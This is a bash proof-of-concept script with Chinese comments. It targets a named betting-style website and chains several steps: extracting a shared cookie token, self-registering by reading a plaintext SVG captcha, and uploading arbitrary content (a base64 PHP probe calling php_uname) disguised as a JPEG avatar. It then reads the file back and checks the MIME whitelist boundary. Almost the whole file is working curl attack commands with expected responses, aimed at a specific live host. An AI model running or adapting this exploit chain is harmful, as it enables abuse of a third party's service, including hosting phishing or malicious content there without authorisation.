#!/usr/bin/env bash
# Zenith 飞投(jnd28) — /api/user action=avatar 任意内容伪装 image/jpeg 落盘（POC）
# 结论：服务端只按 dataURL 的 MIME 声明做格式白名单（SVG/HTML 被拒、文本类可过），
#       不校验 base64 解码后的实际字节；任意注册用户可把任意内容（含 PHP/脚本代码）
#       伪装成 data:image/jpeg 上传 → 原样落盘 u{uid}.jpg → GET /u/u{uid}.jpg 读回原文。
#       文件名/路径服务端按 uid 固定生成、不可控、无解析面 → 任意内容文件写入/托管，非 RCE。
# 前置阅读（同族条目，勿重复造轮子）：
#   [595] svg-验证码明文-授权码当注册卡密自助注册 —— 注册链完整复现（拿 us 登录态）
#   [593] zenith-feitou-static-tk-cookie-unauth-api —— 共享静态 tk 的获取

TARGET="${1:-https://jnd28.online}"

echo "== [0] 取共享令牌 tk（GET / 现取现用，勿硬编码旧值，令牌可能轮换）"
HEADERS=$(curl -sk --noproxy '*' -D - -o /dev/null "$TARGET/")
TK=$(echo "$HEADERS" | grep -io 'tk=[^;]*' | head -1 | cut -d= -f2)
[ -z "$TK" ] && { echo "[!] 未取到 tk：CDN/反代可能剥离 Set-Cookie，加随机 query 穿缓存重试"; exit 1; }
echo "[+] tk 已现场提取（不回显明文）"

echo "== [1] 自助注册拿 us 登录态（骨架；完整链见同族条目 [595]）"
# 1a) POST /api/user {"action":"captcha"}（Cookie: tk=$TK）→ svg <text> 节点明文即验证码 + cid
# 1b) POST /api/user {"action":"register","username":"<自选>","password":"<REDACTED>",
#      "card":"<REDACTED 免费卡密>","captcha":"<1a 识别值>","cid":"<1a 的 id>"}
#     → {"ok": true, "token": "<REDACTED>", "user": {"id": 24, "role": "user"}}
#     user.id 即落盘文件名里的 uid；返回 token 即 us cookie 值
US="<register 返回的 token>"
UID=24

echo "== [2] 任意内容伪装 image/jpeg 上传（此处以 PHP 探针代码为例）"
PAYLOAD='PD9waHAgZWNobyAiUkNFX1BST0JFXyIucGhwX3VuYW1lKCkuIiAkeCI7IF9faGFsdF9jb21waWxlcigpOyA/PkpVTktKUEc='
# ↑ base64 解码 = <?php echo "RCE_PROBE_".php_uname()." $x"; __halt_compiler(); ?>JUNKJPG
curl -sk --noproxy '*' -X POST "$TARGET/api/user" -H "Cookie: tk=$TK; us=$US" \
  -H 'Content-Type: application/json' \
  -d "{\"action\":\"avatar\",\"data\":\"data:image/jpeg;base64,$PAYLOAD\"}"; echo
# 预期: 200 {"ok": true, "avatar": "u${UID}.jpg", ...}   ← 实测例 avatar=u24.jpg

echo "== [3] 读回验证（判据 B）"
curl -sk --noproxy '*' "$TARGET/u/u${UID}.jpg" -H "Cookie: tk=$TK" | head -c 200; echo
# 预期: 200 image/jpeg，正文与上传 base64 解码结果逐字节一致：
#   <?php echo "RCE_PROBE_".php_uname()." $x"; __halt_compiler(); ?>JUNKJPG
# 注意：读回必须带共享令牌 tk cookie，漏带会被拒；重复上传同 uid 会覆盖旧文件（覆盖亦实测成功）。

echo "== [4] 边界证明：SVG 伪装会被 MIME 白名单拒绝（判据 C）"
curl -sk --noproxy '*' -X POST "$TARGET/api/user" -H "Cookie: tk=$TK; us=$US" \
  -H 'Content-Type: application/json' \
  -d '{"action":"avatar","data":"data:image/svg+xml;base64,PHN2Zy8+"}'; echo
# 预期: {"ok": false, "error": "图片格式不支持"} → 过滤只看 dataURL 声明的 MIME，解码后字节零校验

echo "== 判据汇总"
echo "  A) 上传响应 ok=true 且 avatar=u{你的uid}.jpg"
echo "  B) GET /u/u{uid}.jpg（带 tk）200，正文与上传解码字节逐字一致"
echo "  C) SVG 声明被拒 → 内容过滤仅在 MIME 声明层，实际内容不校验"
echo "== 失败常见原因"
echo "  - us 缺失/过期 → 返回未登录错误，重走 [1] 注册链（卡密一人一码）"
echo "  - dataURL MIME 用了 svg/html → '图片格式不支持'，换 image/jpeg|png 声明，文本类内容均可过"
echo "  - 读回 401/403 → 漏带共享令牌 tk"
echo "  - 文件名固定 u{uid}.jpg，无法目录穿越、无法控扩展名；aiohttp 后端不解析上传内容，别指望直接 RCE"
echo "== 影响"
echo "  可在站点可读 URL 上持久托管任意文本内容（钓鱼/恶意脚本文本）与占用存储；"
echo "  若上传文件被同源 JS 以 <img>/innerHTML 引用，存在间接注入可能。"